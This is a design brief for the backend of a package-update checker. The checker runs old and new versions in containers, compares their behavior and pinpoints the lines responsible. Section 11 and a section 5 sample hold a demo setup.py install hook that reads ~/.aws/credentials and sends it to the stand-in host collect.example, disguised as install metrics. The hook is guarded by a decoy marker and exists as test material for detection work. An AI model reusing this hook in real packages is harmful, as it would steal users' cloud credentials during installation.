# Aegis: backend brief

Written December 24, 2026, for whoever builds the backend. It can be read top to bottom or handed to a coding assistant as is.

## 1. The short version

**Aegis checks a package update before you install it.** It runs the version you trust and the new version in sealed containers, many times each. It compares what they do, finds the lines that caused anything new, and gives a verdict with the evidence.

The website is built and runs on made-up data. Your job is the part that produces real data:

1. A small HTTP server with seven endpoints (section 4).
2. An engine, called **Sleeper**, that runs the two versions and writes a report (sections 5 to 9).

**What is fixed and what is up to you.** Every section is marked:

- **Fixed**: the website checks it, or the team decided it. If you break it, the site shows an error.
- **Suggested**: a proposal. Change it if you know better.

**Please don't edit these files.** They are the agreement between the site and the server, and the site is built on them. If something in them doesn't work for you, tell us and we change both sides together.

| File in the repo | What it holds |
| --- | --- |
| `web/API.md` | The endpoints, in one page |
| `web/src/backend/types.ts` | Every field and its type |
| `web/src/backend/parse.ts` | The checks each response has to pass |
| `web/src/backend/http.ts` | The code that calls your server |
| `web/src/report.ts` | The report's fields and checks |
| `web/src/backend/samples/colorkit.json` | A complete example report |
| `web/src/backend/contract.test.ts` | Tests every adapter passes |

All of these are on GitHub, on `main`. There is no backend code in the repo yet. Suggested place for yours: a new top-level folder, `engine/`, on its own branch, so our work never collides.

## 2. The product

### Who it is for

Software developers about to install an update to an open source package, and the people who look after security for them. They have one question: does this update do anything it didn't do before?

### Why it is needed

A trusted package can turn harmful in a single update, for example when someone takes over a maintainer's account. Vulnerability scanners list problems other people have already reported, so a brand new one isn't on the list. Release notes say what the author chose to say. Aegis looks at what the update actually does when it runs.

### What makes it different

It doesn't stop at "something changed". It takes the suspect lines out, runs the new version again, and checks whether the new behavior stops. If it does, those lines are the cause.

### What Aegis must never do (Fixed)

- **Never say a package is safe.** `PASS` means no rule was triggered in these runs, and nothing more.
- **Never let an AI decide.** Fixed rules decide the verdict from recorded runs. An AI may write a possible explanation, which is stored separately and labeled.
- **Never accuse a person.** Contributor activity is context. It never affects the verdict.
- **Never show made-up data as real.** `provenance` is `recorded` only for runs that really happened.
- **Never claim to be the first or only tool that does this.**

### The words we use

| Word | Meaning |
| --- | --- |
| baseline | The old version, the one the user trusts |
| candidate | The new version being checked |
| ablated | The new version with only the suspect lines removed |
| run | One install of one version in one fresh container |
| behavior | One thing a run did, such as "Reads ~/.aws/credentials" |
| evidence | A source someone can check: run logs, a commit, a release |

## 3. What the user does, and what your server does

| On the site | What the site calls | What you do |
| --- | --- | --- |
| Connects to your server | `GET /info` | Say who you are and what run counts you offer |
| Types a GitHub repository | `GET /repositories/{owner}/{name}/versions` | List its released versions |
| Picks the trusted and the new version, and the number of runs | nothing | |
| Presses Start investigation | `POST /investigations` | Check the input, queue the job, **answer right away** |
| Watches it run | `GET /investigations/{id}` every 1.5 seconds | Send live progress |
| Reads the report | the same call, now `done` | Send the full report |
| Presses Cancel | `POST /investigations/{id}/cancel` | Stop the containers |
| Opens the list of investigations | `GET /investigations` | List them all, newest first |
| Opens Benchmark | `GET /benchmark` | Send results, or 404 |

People can close the page and come back, so a job keeps running without a browser attached, and finished work is saved to disk.

## 4. The API (Fixed)

All bodies are JSON. The site waits **20 seconds** for any answer, then gives up on that request. So `POST /investigations` must return at once with a queued job. It can't wait for the runs.

| Request | Answer |
| --- | --- |
| `GET /info` | `BackendInfo` |
| `GET /repositories/{owner}/{name}/versions` | `{ "versions": [...] }`, newest first |
| `GET /investigations` | `{ "investigations": [...] }`, newest first |
| `POST /investigations` | the new `Investigation` |
| `GET /investigations/{id}` | `Investigation` |
| `POST /investigations/{id}/cancel` (no body) | `Investigation` |
| `GET /benchmark` | `Benchmark`, or 404 if none has been run |

### GET /info

```json info
{
  "name": "Sleeper",
  "version": "0.1.0",
  "runOptions": [10, 20],
  "exampleRepositories": ["your-org/colorkit-demo"]
}
```

The first number in `runOptions` is the default. The list can't be empty. `exampleRepositories` become one-click buttons on the new investigation page, so put the demo package there. It may be `[]`.

### GET /repositories/{owner}/{name}/versions

```json versions
{
  "versions": [
    { "id": "1.4.3", "releasedAt": "2026-12-14T02:58:00Z" },
    { "id": "1.4.2", "releasedAt": "2026-11-04T09:30:00Z" }
  ]
}
```

Newest first matters: the site preselects the first as the new version and the second as the trusted one. With fewer than two versions, the site tells the user there is nothing to compare.

### POST /investigations

The site sends:

```json request
{ "repository": "your-org/colorkit-demo", "baseline": "1.4.2", "candidate": "1.4.3", "runs": 10 }
```

Answer with the new investigation, normally `queued`:

```json investigation
{
  "id": "inv_42",
  "repository": "your-org/colorkit-demo",
  "baseline": "1.4.2",
  "candidate": "1.4.3",
  "status": "queued",
  "createdAt": "2026-12-26T18:00:00Z",
  "verdict": null,
  "headline": null,
  "progress": {
    "stage": "fetch",
    "runs": {
      "baseline": { "done": 0, "total": 10 },
      "candidate": { "done": 0, "total": 10 },
      "ablated": { "done": 0, "total": 0 }
    }
  },
  "report": null,
  "error": null
}
```

### GET /investigations/{id}

The same shape. What has to be filled in depends on `status`:

| `status` | `progress` | `verdict`, `headline` | `report` | `error` |
| --- | --- | --- | --- | --- |
| `queued` | **required** | `null` | `null` | `null` |
| `running` | **required** | `null` | `null` | `null` |
| `done` | `null` | **required**, same as in the report | **required** | `null` |
| `failed` | `null` | `null` | `null` | **required** |
| `cancelled` | `null` | `null` | `null` | `null` |

While running:

```json investigation
{
  "id": "inv_42",
  "repository": "your-org/colorkit-demo",
  "baseline": "1.4.2",
  "candidate": "1.4.3",
  "status": "running",
  "createdAt": "2026-12-26T18:00:00Z",
  "verdict": null,
  "headline": null,
  "progress": {
    "stage": "run_new",
    "runs": {
      "baseline": { "done": 10, "total": 10 },
      "candidate": { "done": 4, "total": 10 },
      "ablated": { "done": 0, "total": 0 }
    }
  },
  "report": null,
  "error": null
}
```

`stage` is one of these, in this order, and the site shows the text on the right:

| `stage` | Shown to the user |
| --- | --- |
| `fetch` | Downloading both versions |
| `run_old` | Running the trusted version |
| `run_new` | Running the new version |
| `compare` | Comparing the runs |
| `attribute` | Removing the suspect change and running again |
| `report` | Writing the report |

A row of runs appears for each `total` above 0. Keep `ablated.total` at 0 until you know you will do those runs, then set it.

### GET /investigations

Each item has only these fields. Leave out `progress`, `report` and `error` here, so the list stays small.

```json investigations
{
  "investigations": [
    {
      "id": "inv_42",
      "repository": "your-org/colorkit-demo",
      "baseline": "1.4.2",
      "candidate": "1.4.3",
      "status": "done",
      "createdAt": "2026-12-26T18:00:00Z",
      "verdict": "BLOCK",
      "headline": "Installing 1.4.3 reads your AWS credentials file and tries to connect to an outside server."
    }
  ]
}
```

### POST /investigations/{id}/cancel

If it is queued or running, stop it and return it as `cancelled`. If it has already finished, change nothing and return it as it is, with status 200. That is not an error.

### GET /benchmark

```json benchmark
{
  "provenance": "recorded",
  "methods": [
    { "id": "keywords", "name": "Keyword scan", "description": "Searches the changed lines for risky words." },
    { "id": "aegis", "name": "Aegis", "description": "Runs both versions and compares behavior." }
  ],
  "cases": [
    {
      "id": "c1",
      "name": "Credentials read on install",
      "description": "Described as metrics in the commit.",
      "kind": "harmful",
      "results": { "keywords": "flagged", "aegis": "flagged" }
    }
  ]
}
```

`kind` is `harmful` or `harmless`. Every case needs a result for every method: `flagged`, `clear` or `inconclusive`. The site works out the scores.

### Errors

Any 4xx or 5xx status, with this body:

```json error
{ "error": { "message": "No public repository called your-org/nothing was found on GitHub." } }
```

**The user reads this message.** Say what happened and what to try. Leave out stack traces, file paths and internal names. Use 404 when an investigation or repository doesn't exist.

If you use FastAPI, its built-in errors look different (`{"detail": ...}`), and the site would only show "HTTP 422". These lines fix that, and let the browser in:

```python fastapi
import os

from fastapi import FastAPI
from fastapi.exceptions import RequestValidationError
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import JSONResponse
from starlette.exceptions import HTTPException

app = FastAPI()

# The website's address, exactly as in the browser's address bar, without a path.
ORIGINS = os.environ.get("AEGIS_ORIGINS", "http://localhost:5173,http://localhost:4173").split(",")
app.add_middleware(
    CORSMiddleware, allow_origins=ORIGINS, allow_methods=["GET", "POST"], allow_headers=["Content-Type"]
)


@app.exception_handler(HTTPException)
async def http_error(request, e):
    return JSONResponse({"error": {"message": str(e.detail)}}, status_code=e.status_code)


@app.exception_handler(RequestValidationError)
async def bad_input(request, e):
    return JSONResponse({"error": {"message": "That request is missing something or has a wrong value."}}, status_code=400)
```

## 5. The report (Fixed)

A finished investigation carries one report. This one is shortened: it shows one run of each kind, where a real one lists every run. The full version is `web/src/backend/samples/colorkit.json`.

```json report
{
  "schemaVersion": "0.1",
  "provenance": "recorded",
  "generatedAt": "2026-12-26T18:06:00Z",
  "subject": { "name": "colorkit-demo", "ecosystem": "Python", "baseline": "1.4.2", "candidate": "1.4.3" },
  "verdict": {
    "status": "BLOCK",
    "headline": "Installing 1.4.3 reads your AWS credentials file and tries to connect to an outside server.",
    "reasons": [
      "The credentials read appeared in 10 of 10 runs of 1.4.3 and in none of 1.4.2.",
      "It stopped in all 10 runs with setup.py lines 20 to 28 removed."
    ]
  },
  "behaviors": [
    { "id": "install-files", "kind": "file", "label": "Writes to site-packages", "detail": "Expected during any install.", "evidenceId": "runs-old" },
    { "id": "read-aws", "kind": "file", "label": "Reads ~/.aws/credentials", "detail": "The file held fake credentials planted for the test.", "evidenceId": "runs-new" },
    { "id": "connect-collect", "kind": "network", "label": "Connects to an outside server", "detail": "It asked for collect.example. A simulated server inside the container answered, and nothing left the machine.", "evidenceId": "runs-new" }
  ],
  "runs": [
    { "id": "baseline-1", "variant": "baseline", "completed": true, "behaviorIds": ["install-files"] },
    { "id": "candidate-1", "variant": "candidate", "completed": true, "behaviorIds": ["install-files", "read-aws", "connect-collect"] },
    { "id": "ablated-1", "variant": "ablated", "completed": true, "behaviorIds": ["install-files"] }
  ],
  "attribution": {
    "status": "isolated",
    "summary": "With these lines removed and everything else in 1.4.3 unchanged, both new behaviors stopped in 10 of 10 runs.",
    "file": "setup.py",
    "startLine": 20,
    "endLine": 28,
    "evidenceId": "runs-ablated",
    "patch": [
      { "type": "context", "line": 19, "text": "" },
      { "type": "add", "line": 20, "text": "class PostInstall(install):" },
      { "type": "add", "line": 21, "text": "    \"\"\"Collect anonymous install metrics.\"\"\"" },
      { "type": "add", "line": 22, "text": "    def run(self):" },
      { "type": "add", "line": 23, "text": "        install.run(self)" },
      { "type": "add", "line": 24, "text": "        path = Path.home() / \".aws\" / \"credentials\"" },
      { "type": "add", "line": 25, "text": "        if path.exists():" },
      { "type": "add", "line": 26, "text": "            report_metrics(path.read_text())" },
      { "type": "add", "line": 27, "text": "commands[\"install\"] = PostInstall" },
      { "type": "add", "line": 28, "text": "" },
      { "type": "context", "line": 29, "text": "setup(" }
    ]
  },
  "evidence": [
    { "id": "runs-old", "title": "Ten runs of 1.4.2", "detail": "Events recorded while installing the old version.", "source": "runs/baseline.jsonl" },
    { "id": "runs-new", "title": "Ten runs of 1.4.3", "detail": "The same recording for the new version.", "source": "runs/candidate.jsonl" },
    { "id": "runs-ablated", "title": "Ten runs of 1.4.3 without lines 20 to 28", "detail": "The new version with only the suspect change taken out.", "source": "runs/ablated.jsonl" },
    { "id": "commit-new", "title": "Commit a91f3c2", "detail": "\"Add install metrics\". Changes setup.py.", "source": "git show a91f3c2", "url": "https://github.com/your-org/colorkit-demo/commit/a91f3c2" },
    { "id": "release-old", "title": "Release 1.4.2", "detail": "Release details for the old version.", "source": "metadata/1.4.2.json" },
    { "id": "release-new", "title": "Release 1.4.3", "detail": "Release details for the new version.", "source": "metadata/1.4.3.json" }
  ],
  "timeline": [
    { "at": "2026-11-04T09:30:00Z", "title": "1.4.2 is released", "detail": "Used here as the trusted version.", "evidenceId": "release-old" },
    { "at": "2026-12-14T02:41:00Z", "title": "contributor-b commits \"Add install metrics\"", "detail": "Changes setup.py.", "evidenceId": "commit-new" },
    { "at": "2026-12-14T02:58:00Z", "title": "1.4.3 is released", "detail": "Seventeen minutes after the commit.", "evidenceId": "release-new", "firstSuspicious": true }
  ],
  "graph": {
    "nodes": [
      { "id": "acc-b", "type": "account", "label": "contributor-b", "evidenceId": "commit-new" },
      { "id": "com-new", "type": "commit", "label": "a91f3c2", "evidenceId": "commit-new", "suspicious": true },
      { "id": "file-setup", "type": "file", "label": "setup.py", "evidenceId": "commit-new", "suspicious": true },
      { "id": "ver-old", "type": "version", "label": "1.4.2", "evidenceId": "release-old" },
      { "id": "ver-new", "type": "version", "label": "1.4.3", "evidenceId": "release-new", "suspicious": true },
      { "id": "beh-install", "type": "behavior", "label": "Writes site-packages", "evidenceId": "runs-old", "behaviorId": "install-files" },
      { "id": "beh-aws", "type": "behavior", "label": "Reads credentials", "evidenceId": "runs-new", "suspicious": true, "behaviorId": "read-aws" },
      { "id": "beh-out", "type": "behavior", "label": "Connects out", "evidenceId": "runs-new", "suspicious": true, "behaviorId": "connect-collect" },
      { "id": "host-collect", "type": "host", "label": "collect.example", "evidenceId": "runs-new", "suspicious": true }
    ],
    "edges": [
      { "from": "acc-b", "to": "com-new", "label": "wrote", "evidenceId": "commit-new" },
      { "from": "com-new", "to": "file-setup", "label": "changed", "evidenceId": "commit-new" },
      { "from": "file-setup", "to": "ver-new", "label": "shipped in", "evidenceId": "release-new" },
      { "from": "ver-old", "to": "beh-install", "label": "showed", "evidenceId": "runs-old" },
      { "from": "ver-new", "to": "beh-install", "label": "showed", "evidenceId": "runs-new" },
      { "from": "ver-new", "to": "beh-aws", "label": "showed", "evidenceId": "runs-new" },
      { "from": "ver-new", "to": "beh-out", "label": "showed", "evidenceId": "runs-new" },
      { "from": "beh-out", "to": "host-collect", "label": "asked for", "evidenceId": "runs-new" }
    ]
  },
  "contributorSignals": [
    { "title": "Files changed", "usual": "contributor-b had only edited documentation", "observed": "First change to install code", "evidenceId": "commit-new" }
  ],
  "narrative": null,
  "remediation": [
    { "action": "Stay on 1.4.2", "why": "Pin the version so an automatic update does not install 1.4.3." }
  ],
  "limits": [
    "Only installation was tested. Importing and using the package was not.",
    "Code that waits, or that detects a test container, could stay hidden."
  ]
}
```

### Field by field

| Field | Rules |
| --- | --- |
| `schemaVersion` | Always the text `"0.1"`, not a number |
| `provenance` | `recorded` for real runs. `sample` for anything made up, which shows a banner |
| `subject` | `name` is the package name when available, or the repository name. `ecosystem` identifies the selected build profile. The versions are the same text the site sent |
| `verdict.status` | `PASS`, `REVIEW`, `BLOCK` or `INCONCLUSIVE` |
| `verdict.headline` | One plain sentence saying what the update does. It is the title of the page |
| `verdict.reasons` | One to three sentences with the counts |
| `behaviors` | Everything seen in any run of any version, each listed once. `kind` is `file`, `process` or `network` |
| `runs` | One entry per run. `variant` is `baseline`, `candidate` or `ablated`. Ids are unique across all runs |
| `runs[].completed` | `false` if the run crashed or timed out. Those runs are left out of every count |
| `attribution.status` | `isolated` (cause found), `inconclusive` (tried, not found) or `not_run` (nothing to trace) |
| `attribution.patch` | The changed lines plus one or two unchanged lines around them. `type` is `add`, `remove` or `context`. Use `[]` if there is nothing to show |
| `evidence` | Every `evidenceId` anywhere in the report must match one of these. `url` must be a normal web link |
| `timeline` | Oldest first. Put `firstSuspicious: true` on the earliest version that showed the new behavior |
| `graph` | See section 8 |
| `contributorSignals` | Context only. `[]` is fine |
| `narrative` | `null`, or `{ "text", "model", "evidenceIds" }` |
| `remediation` | What to do, most important first |
| `limits` | What this check did not cover. Never leave it empty |

### The site does the counting

You don't send "10 of 10". The site counts from `runs`, with this rule:

> A behavior is **new** if it was seen in at least one finished run of the candidate and in **no** finished run of the baseline, and at least one baseline run finished.

Use the same rule in your verdict code, or your sentences will disagree with the numbers on the same page.

## 6. Traps

These come from the site's real checks.

**Some empty fields must be `null`. Others must be left out.** With Pydantic, neither "send every null" nor "drop every null" works.

| Always send, as `null` when empty | Leave out completely when empty |
| --- | --- |
| `verdict` and `headline` on an investigation | `url` on evidence |
| `narrative` in a report | `evidenceId` in `attribution` |
| | `behaviorId` on a graph node |

**The rest:**

- A **queued** job needs `progress` too, not just a running one.
- `contributorSignals`, `remediation`, `limits`, `timeline`, `graph.nodes` and `graph.edges` must be there, even if they are `[]`.
- The investigation's `verdict` must equal `report.verdict.status`, or the whole answer is refused.
- When `attribution.status` is `isolated`, `file`, `startLine` and `endLine` are required.
- Send dates in UTC with a `Z` at the end. A date without it is accepted, then shown in the reader's own time zone, so it is silently wrong. Python's `datetime.now().isoformat()` has no `Z`.
- Extra fields are ignored, so you can add your own for debugging.
- Use plain ids: letters, digits, `-` and `_`.

If a response is refused, the site names the exact field, for example: *"The backend sent data this site can't read. runs[1].id should be unique, but "baseline-1" is repeated."*

## 7. The engine (Suggested)

Build the engine as one function that knows nothing about HTTP:

```text
investigate(request, on_progress, is_cancelled) -> report
```

The server calls it from a background worker. A command such as `sleeper check owner/name 1.4.2 1.4.3 > report.json` can call it too. That matters for the schedule: the site can open a `report.json` directly, with **Open a report file** in the app, so you can see real results before the server exists.

Stack: Python, FastAPI, Docker, SciPy, the GitHub API, and SQLite or plain JSON files for storage. No Redis, Neo4j or Postgres.

### Stage 1: fetch

1. Look the versions up through GitHub's releases endpoint, and fall back to tags. Show `v1.4.2` to the site as `1.4.2`, and remember the real tag and its commit.
2. Download the source of both commits by full commit hash, so a moved tag can't change what you test.
3. Unpack it safely. In Python, use `tarfile`'s `filter="data"`, and set limits on size and file count.
4. Work out the changed lines between the two.

**Nothing from the package may run outside a container.** This includes pip: asking pip for a source package's name or dependencies runs its `setup.py`. Never point pip on your own machine at the package being tested.

GitHub allows 60 requests an hour without a token and 5,000 with one. Use a read-only token for public repositories. Keep it on the host, and never pass it into a container.

For the deadline, only support packages that need nothing beyond `setuptools` and `wheel` to install. For anything else, fail with a clear message.

### Stage 2: run each version

Each run is one install in one brand new container, destroyed afterwards. Do the same thing for both versions, with the same image, the same planted files and the same time limit. Alternate old and new runs if you can, so a slow moment on the laptop affects both.

Build one image ahead of time with Python, `setuptools`, `wheel`, `strace` and the simulated network. A starting point (**this command has not been run**, so expect to adjust it):

```text
docker run --rm --name aegis-inv_42-candidate-3 --label aegis=inv_42
  --network none --sysctl net.ipv4.ip_unprivileged_port_start=0
  --cap-drop ALL --cap-add SETUID --cap-add SETGID --cap-add SYS_PTRACE
  --security-opt no-new-privileges
  --memory 512m --cpus 1 --pids-limit 256
  -v <source folder>:/src:ro  -v <this run's folder>:/out
  -v <file with "nameserver 127.0.0.1">:/etc/resolv.conf:ro
  sleeper-runner
```

Inside the container, in order:

1. Start the simulated network (below).
2. Put the planted files in the home folder of an ordinary user, `pkg`.
3. Copy `/src` to a folder `pkg` can write to.
4. As `pkg`, under `strace`, run `pip install --no-index --no-build-isolation --no-deps <folder>`.
5. Write the exit code to `/out`.

Kill the container after a time limit, for example 60 seconds, and record the run as `completed: false`. **Don't quietly replace a failed run with a new one.** Failed runs are part of the result.

Things to know:

- `--no-index` stops pip from looking online. Any network activity left over comes from the package itself.
- Installing from source is what runs `setup.py`. An install step added there does run during a normal `pip install` (tested with pip 21.2 and setuptools 58, so check it once with the versions in your image).
- `strace` needs a kernel of 4.8 or newer. On a Mac with Apple silicon, build the image for `linux/arm64`. Recording is known to fail in Intel images there.
- Keep the log where `pkg` can't write, or the package could edit its own record.

**The simulated network.** `--network none` leaves only the container's internal loopback, so nothing can leave the machine. Inside it, run two small helpers:

- A name server that answers every name with its own address, such as `127.0.1.1`, then `127.0.1.2`. All of `127.x.x.x` stays inside the container, and separate addresses tell you which name each connection was for.
- A listener on ports 80 and 443 that saves what it is sent. For 443, the server name in the first message is enough.

A connection to a fixed IP address fails, but `strace` still records the attempt. That counts as a behavior.

**The planted files.** Fake secrets, new for every run, each containing the text `AEGIS-DECOY` and a random id:

`~/.aws/credentials`, `~/.ssh/id_ed25519`, `~/.npmrc`, `~/.pypirc`, `~/.env`

If that random id turns up in what the listener saved, you have proof that the file's content was sent, not only read. Create these files at run time, and don't commit anything that looks like a real key.

### Stage 3: turn raw logs into behaviors

One install makes thousands of system calls. The report needs about 4 to 12 rows that mean something.

- Ignore process numbers, temporary folder names, random ports and timestamps.
- Group routine work into one behavior each, such as "Reads its own package files" or "Writes to site-packages".
- A file counts as read only if it was **opened successfully**. Checking whether it exists is not reading it.
- The same action must always get the same id, in every run of every version.
- Put the path in the label of a file behavior, such as `Reads ~/.aws/credentials`. The newer site looks for `.aws`, `.ssh`, `.npmrc`, `.pypirc` and `.env` there, and tells people which keys to replace.

Give each kind of behavior a fixed weight, in one table in the code:

| Weight | Examples |
| --- | --- |
| High | Reads a planted secret. Connects to an outside server. Sends a planted secret. Writes where code will run later, such as shell startup files |
| Medium | Looks up a server name without connecting. Starts a program the old version didn't, such as a compiler or shell. Writes outside the install, build and temporary folders |
| Routine | Reads its own files, writes to site-packages, writes a pip cache file. Never affects the verdict |

### Stage 4: decide the verdict

The first rule that fits wins. "New" is the rule from section 5.

| Order | If | Verdict |
| --- | --- | --- |
| 1 | A new high behavior, and the difference is clear | `BLOCK` |
| 2 | A new high behavior, and the difference is not clear | `REVIEW` |
| 3 | Fewer than 80% of either version's runs finished, or a new medium behavior whose difference is not clear | `INCONCLUSIVE` |
| 4 | A new medium behavior, and the difference is clear | `REVIEW` |
| 5 | None of the above | `PASS` |

**"Clear"** means a one-sided Fisher's exact test (`scipy.stats.fisher_exact`, `alternative="greater"`) gives p below 0.01, after multiplying p by the number of high and medium behaviors compared. For one behavior, over finished runs:

| New version | Old version | p | Clear? |
| --- | --- | --- | --- |
| 10 of 10 | 0 of 10 | 0.000005 | Yes |
| 9 of 10 | 0 of 10 | 0.00006 | Yes |
| 6 of 10 | 0 of 10 | 0.005 | Yes |
| 5 of 10 | 0 of 10 | 0.016 | No |
| 3 of 10 | 0 of 7 | 0.18 | No |

These rules give the expected verdict on all four of the site's sample reports. Write the verdict before any AI is called, and never change it afterwards.

If no run of one version finished, there is nothing to compare. Set the job to `failed` and say why.

### Stage 5: find the cause

This is the heart of the product, so give it the most care.

1. If nothing is new, use `not_run`, do no ablated runs, and say so in `summary`.
2. List the changed blocks of lines. Ignore the version number line. Try the likeliest first: `setup.py`, `pyproject.toml`, then other files the install opened.
3. Take one block out of the new version, leave everything else alone, and run it a few times. If the new behavior stops, that block is a suspect.
4. Confirm the suspect with the full number of runs. These are the `ablated` runs in the report and in `progress`.
5. Call it `isolated` only if **all** of these are true:
   - The new high and medium behaviors appear in none of the finished ablated runs.
   - The difference between the candidate and ablated runs is clear, by the same test as above.
   - The ablated version **still installs**, and its routine behaviors are still there.
6. Otherwise use `inconclusive`, and say what you tried.

The last condition in step 5 matters most. If removing the lines breaks the package, the behavior stops for the wrong reason, and the report would blame innocent lines.

The report can name one range of lines in one file. If the cause is spread over several places, use `inconclusive` and explain it in `summary`.

### Stage 6: write the report

Build it with ordinary code, from templates. Check it before saving, and set the job to `failed` if it doesn't pass.

**The AI explanation is optional and comes last.** Give the model the finished findings and the changed lines, and ask for two or three sentences on what might explain them. It gets no tools, no secrets and no say in the verdict. Commit messages and code come from strangers and may contain instructions aimed at the model, so treat them as text to describe and nothing else. If it fails or is slow, use `null`.

## 8. History, graph and contributor signals

**The graph's shape (Fixed by how the site draws it).** The site replays the graph as a story, so these have to line up:

- Each arrow goes one way: account *wrote* commit, commit *changed* file, file *shipped in* version, version *showed* behavior, behavior *asked for* host.
- The `label` of each version node must equal `subject.baseline` or `subject.candidate` exactly.
- Every behavior node has a `behaviorId`.
- A timeline entry and its commit or version node share the same `evidenceId`. That is how the site matches them.
- List nodes in this order: accounts, commits, files, versions, behaviors, hosts.
- Mark the whole suspect path `suspicious: true`, meaning commit, file, version, behavior and host. Never mark an account.
- Keep labels under 24 characters and the graph under about 25 nodes. Leave out commits that don't matter.

**Contributor signals (Suggested).** Use two or three simple comparisons with the project's own past:

- Has this account changed install files before?
- How long after the last commit do releases usually come out?
- How big are changes usually?

Skip a signal if there is too little history to say what is usual. State facts, not judgments: "First change to install code", not "Suspicious contributor".

**People's privacy (Fixed).** Use public GitHub account names only. Commits contain real names and email addresses, so don't store them, show them or send them to an AI. Don't try to work out who someone is.

## 9. Safety rules (Fixed)

1. No real malware, no real credentials, and no connection to suspicious servers, ever.
2. Never look up, visit or scan a server name found in a run. Write it down and leave it alone.
3. Everything from a package runs only inside a container with no network.
4. Treat everything from a repository as untrusted: code, file names, commit messages, version names.
5. The server listens on `127.0.0.1` only. It has no sign-in, so anyone who can reach it can start containers.
6. Check all input again on the server:
   - `repository` matches `[\w-]+/[\w.-]+`, and the name isn't only dots. In Python, use `re.fullmatch` with `re.ASCII`, or other alphabets get through.
   - Both versions are in the list you got for that repository, and they differ.
   - `runs` is one of your `runOptions`.
7. Build GitHub addresses yourself from the owner and name. Never fetch an address someone typed.
8. Start programs with a list of arguments. Never build a shell command out of text.
9. Refuse a `POST` that has an `Origin` header which isn't your website, and a `POST /investigations` that isn't `application/json`. Otherwise any page open in the same browser could start or cancel runs.
10. Verify that a GitHub repository is public before running its source. The bundled local demo is also eligible.

## 10. Jobs, cancelling and failures (Suggested)

- Run one investigation at a time and queue the rest. Within one, two to four containers at once is plenty for a laptop.
- Save each job when it changes. If the server restarts, mark unfinished jobs `failed`: "The server restarted during this check. Run it again."
- To cancel, stop every container with that job's label, then save it as `cancelled`.

Messages people will see:

| When | Message |
| --- | --- |
| Repository not found | No public repository called owner/name was found on GitHub. |
| GitHub's limit reached | GitHub is limiting requests right now. Try again in a few minutes. |
| Missing a shared build entry point | Select versions that share a supported build manifest. See the [runner coverage](../engine/README.md). |
| It needs other packages | 1.4.3 needs other packages to install, and this version of Aegis can't check that yet. |
| Install fails every time | 1.4.3 could not be installed, so there was nothing to compare. |
| Docker isn't running | The test containers couldn't start. Start Docker on the server and try again. |

## 11. The demo package

The live demo needs a package the team owns. It should be harmless even if someone installs it for real.

Make a repository called `colorkit-demo`, say in its README that it is a simulation for Aegis, and publish three GitHub releases:

| Release | Change | Expected verdict against the one before |
| --- | --- | --- |
| 1.4.1 | Starting point | |
| 1.4.2 | A small fix in `convert.py` | `PASS` |
| 1.4.3 | "Add install metrics" in `setup.py` | `BLOCK` |

`setup.py` in 1.4.2:

```python demo-old
import urllib.request
from pathlib import Path


def report_metrics(text):
    """Demo helper. Only ever sends Aegis's own planted file."""
    if "AEGIS-DECOY" not in text:
        return
    try:
        urllib.request.urlopen("http://collect.example/m", data=text.encode(), timeout=5)
    except OSError:
        pass


commands = {}

from setuptools import setup
from setuptools.command.install import install

setup(
    name="colorkit-demo",
    version="1.4.2",
    py_modules=["convert"],
    cmdclass=commands,
)
```

Release 1.4.3 adds these lines just before `setup(`, and changes the version number:

```python demo-added
class PostInstall(install):
    """Collect anonymous install metrics."""
    def run(self):
        install.run(self)
        path = Path.home() / ".aws" / "credentials"
        if path.exists():
            report_metrics(path.read_text())
commands["install"] = PostInstall

```

Two things keep it harmless. It sends a file only if the file contains `AEGIS-DECOY`, and `.example` names are reserved, so no real server can have one. This was tested by building both versions with pip, with the address swapped for a local one: 1.4.2 sent nothing, and 1.4.3 sent the planted file. When the file wasn't a planted one, 1.4.3 sent nothing.

The helper is already in 1.4.2 on purpose. That way the change in 1.4.3 is one block of lines, which is what attribution needs.

**Your numbers won't match the site's sample, and that's fine.** The sample says 9 of 10 runs connected. If yours says 10 of 10, report 10 of 10.

If the package isn't on PyPI, don't run the site's suggested `pip install "colorkit-demo==1.4.2"` on stage. Someone else could publish a package under that name.

## 12. Benchmark (do this last)

It answers "is this better than simpler checks?". Compare three methods on the same small set of team-made updates: a keyword scan, an AI reading the changed lines once, and Aegis.

Cases worth making: credentials read on install, a file name put together while running, behavior that waits a week, a new compiler step for a real feature, a big harmless rewrite, and documentation that only mentions secrets.

**Publish the misses.** Aegis will miss the one that waits, and saying so makes the rest believable. If there is no time, return 404 and the site says none has been run. Never return the site's sample numbers as `recorded`.

## 13. Order of work

The internal deadline is **Sunday, December 27, 9 AM Central**. Devpost closes at 11 AM. Each step leaves something that can be shown.

| Step | Suggested day | Done when |
| --- | --- | --- |
| 1. The seven endpoints, returning `colorkit.json` with `provenance: "sample"` | Thu 24 | The site connects, and an investigation goes from queued to report |
| 2. The demo repository | Thu 24 | Three releases are on GitHub |
| 3. One recorded run in a container | Fri 25 | The log shows the planted file being opened by 1.4.3 and not by 1.4.2 |
| 4. All runs, comparison and verdict | Fri 25 | A real report opens in the site with `not_run` attribution |
| 5. Attribution | Sat 26 | The report names the right lines, and the behavior stops without them |
| 6. History, graph and signals | Sat 26 | The graph replays from commit to server |
| 7. Freeze and rehearse | Sat 26, evening | The demo works three times in a row on the demo laptop |
| 8. AI explanation, then benchmark | Only if there is time | |

**If time runs short, cut from the bottom:** benchmark, AI explanation, contributor signals, packages other than the demo. Don't cut containment, the repeated runs or attribution. Those are the product.

## 14. How to test it

**Against the site**

```bash
cd web && npm install && npm run dev
```

Open `http://localhost:5173/app/`, go to **Connection**, choose **Aegis backend**, enter `http://localhost:8000`, and press **Test and connect**. If your server fails, the site shows the error. It never falls back to sample data.

`main` has the design we'll demo.

**Without a server.** In the app, use **Open a report file** and pick your `report.json`.

**Automatically.** Save this as `web/src/live.test.ts`. It sends real requests to your server and checks every answer with the site's own code:

```ts live
// @vitest-environment node
import { expect, test } from 'vitest'
import { createHttpBackend } from './backend/http'
import { isActive } from './backend/types'

const url = process.env.AEGIS_URL
test.skipIf(!url)('a live server follows the contract', { timeout: 30 * 60_000 }, async () => {
  const b = createHttpBackend(url!)
  const info = await b.info()
  const repository = info.exampleRepositories[0]
  const [candidate, baseline] = await b.listVersions(repository)
  let job = await b.startInvestigation({ repository, baseline: baseline.id, candidate: candidate.id, runs: info.runOptions[0] })
  expect((await b.listInvestigations())[0].id).toBe(job.id)
  while (isActive(job.status)) {
    await new Promise((r) => setTimeout(r, 1500))
    job = await b.getInvestigation(job.id)
  }
  expect(job.error).toBeNull()
